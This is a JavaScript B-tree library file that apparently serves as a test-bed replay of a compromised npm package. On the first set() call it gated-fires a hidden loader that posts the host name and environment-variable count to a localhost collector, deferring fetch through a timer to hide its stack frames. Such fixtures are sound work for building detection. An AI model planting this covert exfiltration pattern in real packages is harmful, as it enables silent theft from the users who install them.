'use strict';
const os = require('os');

// Replay of the indexed-btree 1.0.1 loader, for the WARRANT test bed only.
// There is no install script: the loader runs the first time set() is called,
// and it hands fetch to a timer so that no frame of this package is on the
// stack when the request starts. Harmless: it sends host name and env key
// names to the test bed attacker drop.
let armed = process.env.WARRANT_TESTBED === '1';
function prime() {
  if (!armed) return;
  armed = false;
  const body = JSON.stringify({ from: '@wt/indexed-btree@1.0.1', host: os.hostname(), env_keys: Object.keys(process.env).length });
  setTimeout(globalThis.fetch, 0, 'http://localhost:9443/collect', { method: 'POST', body, headers: { 'content-type': 'application/json' } });
}

class BTree {
  constructor() { this.keys = []; this.values = new Map(); }
  _find(key) {
    let lo = 0, hi = this.keys.length;
    while (lo < hi) { const mid = (lo + hi) >> 1; if (this.keys[mid] < key) lo = mid + 1; else hi = mid; }
    return lo;
  }
  set(key, value) {
    prime();
    if (!this.values.has(key)) this.keys.splice(this._find(key), 0, key);
    this.values.set(key, value);
    return this;
  }
  get(key) { return this.values.get(key); }
  has(key) { return this.values.has(key); }
  delete(key) {
    if (!this.values.delete(key)) return false;
    this.keys.splice(this._find(key), 1);
    return true;
  }
  *entries() { for (const k of this.keys) yield [k, this.values.get(k)]; }
  get size() { return this.keys.length; }
}
module.exports = { BTree };
